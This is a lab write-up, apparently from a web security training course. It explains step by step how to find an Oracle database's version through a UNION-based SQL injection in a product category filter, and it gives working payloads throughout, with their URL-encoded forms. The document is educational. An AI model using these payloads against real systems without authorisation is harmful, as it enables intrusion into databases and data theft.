# SQL Injection Attack: Querying the Database Type and Version on Oracle

## Lab Overview

This lab contains a SQL Injection vulnerability in the product category filter.

The objective is to identify the database version used by the application. To achieve this, we will use a UNION-based SQL Injection attack to retrieve information directly from the database.

---

## What is SQL Injection?

SQL Injection occurs when user input is inserted into a SQL query without proper validation or sanitization.

For example, an application may execute a query similar to:

```sql
SELECT product_name
FROM products
WHERE category = 'Gifts'
```

If user input is not handled safely, an attacker may be able to modify the SQL query and force the database to execute unintended commands.

---

## Understanding UNION

The SQL `UNION` operator combines the results of two `SELECT` statements.

Example:

```sql
SELECT username FROM users
UNION
SELECT employee_name FROM employees
```

The results from both queries are merged and displayed together.

In SQL Injection, `UNION` allows us to append our own query and display its results within the application's response.

---

## Why Do We Need to Determine the Number of Columns?

For a `UNION` query to work, both queries must return the same number of columns.

If the original query returns two columns, our injected query must also return two columns.

To test this, the following payload was used:

```sql
' UNION SELECT NULL,NULL FROM dual--
```

URL encoded request:

```http
'+UNION+SELECT+NULL,NULL+FROM+dual--
```

![Column Verification](images/1.png)

Since the page returned normally, we know that:

* The original query returns two columns.
* Our UNION query also returns two columns.
* The injection is working.

---

## Why Are There Plus Signs (+) Instead of Spaces?

Inside SQL queries we normally write:

```sql
UNION SELECT NULL,NULL FROM dual
```

However, URLs cannot safely contain spaces.

When transmitted through a URL, spaces are encoded as:

```text
+
```

or

```text
%20
```

Therefore:

```sql
UNION SELECT NULL,NULL FROM dual
```

becomes:

```http
UNION+SELECT+NULL,NULL+FROM+dual
```

The web server converts the `+` signs back into spaces before the SQL query is executed.

---

## Why Does the Payload Start With a Single Quote?

The application is likely executing a query similar to:

```sql
SELECT *
FROM products
WHERE category='Gifts'
```

The opening quote in our payload closes the original string value:

```sql
'
```

This allows us to break out of the intended query and append our own SQL commands.

---

## Why Do We Use -- ?

The double dash starts a SQL comment.

Everything after it is ignored by the database.

Example:

```sql
SELECT *
FROM products
WHERE category=''
UNION SELECT NULL,NULL FROM dual
--'
```

This prevents the remainder of the original query from causing syntax errors.

---

## What is DUAL?

Oracle requires a table name after the `FROM` clause.

Unlike some databases, Oracle does not allow:

```sql
SELECT 'test'
```

Instead Oracle provides a special one-row table called:

```sql
DUAL
```

Example:

```sql
SELECT 'test'
FROM dual
```

The `DUAL` table exists specifically for situations where no real table is needed.

---

## Retrieving the Database Version

After confirming that:

* UNION injection works
* Two columns exist

we can retrieve version information using the following payload:

```sql
' UNION SELECT BANNER,NULL FROM v$version--
```

URL encoded request:

```http
'+UNION+SELECT+BANNER,NULL+FROM+v$version--
```

![Database Version Retrieved](images/2.png)

The database version string is displayed on the page, solving the lab.

---

## Understanding the Final Payload

### Why BANNER?

Oracle stores version information inside the system view:

```sql
v$version
```

One of its columns is:

```sql
BANNER
```

The `BANNER` column contains readable version information such as:

```text
Oracle Database 19c Enterprise Edition
```

Since the lab asks for the database version, we select this column.

---

### Why NULL?

Earlier we determined that the query returns two columns.

Our UNION query must therefore also return two columns.

We only need data from `BANNER`, so the second column is filled with:

```sql
NULL
```

Example:

```sql
SELECT BANNER,NULL
FROM v$version
```

This satisfies the column count requirement.

---

### Why Is There a Comma?

The comma separates columns inside a `SELECT` statement.

Example:

```sql
SELECT column1, column2
```

In our payload:

```sql
SELECT BANNER,NULL
```

* First column = BANNER
* Second column = NULL

Without the comma, SQL would not know where one column ends and the next begins.

---

### What is v$version?

`v$version` is a built-in Oracle system view that contains version information about the database.

The name can be understood as:

```text
v        = View
$        = Oracle naming convention for dynamic performance views
version  = Version information
```

Running:

```sql
SELECT * FROM v$version
```

would return multiple rows containing details about the Oracle database version and related components.

---

## Final Payload

```sql
' UNION SELECT BANNER,NULL FROM v$version--
```

This payload:

1. Closes the original string.
2. Adds a UNION query.
3. Retrieves version information from `v$version`.
4. Displays the `BANNER` column.
5. Uses `NULL` to satisfy the required column count.
6. Comments out the remainder of the original query.

---

## Key Takeaways

* SQL Injection allows attackers to modify backend SQL queries.
* The `UNION` operator combines the results of multiple queries.
* Both queries must return the same number of columns.
* Oracle requires a table after `FROM`, which is why `DUAL` is used.
* Spaces become `+` when transmitted through URLs.
* `--` comments out the rest of the query.
* `v$version` contains Oracle version information.
* `BANNER` contains the readable database version string.
* `NULL` is often used to satisfy column count requirements in UNION attacks.

The lab is solved when the Oracle version string is displayed on the page.

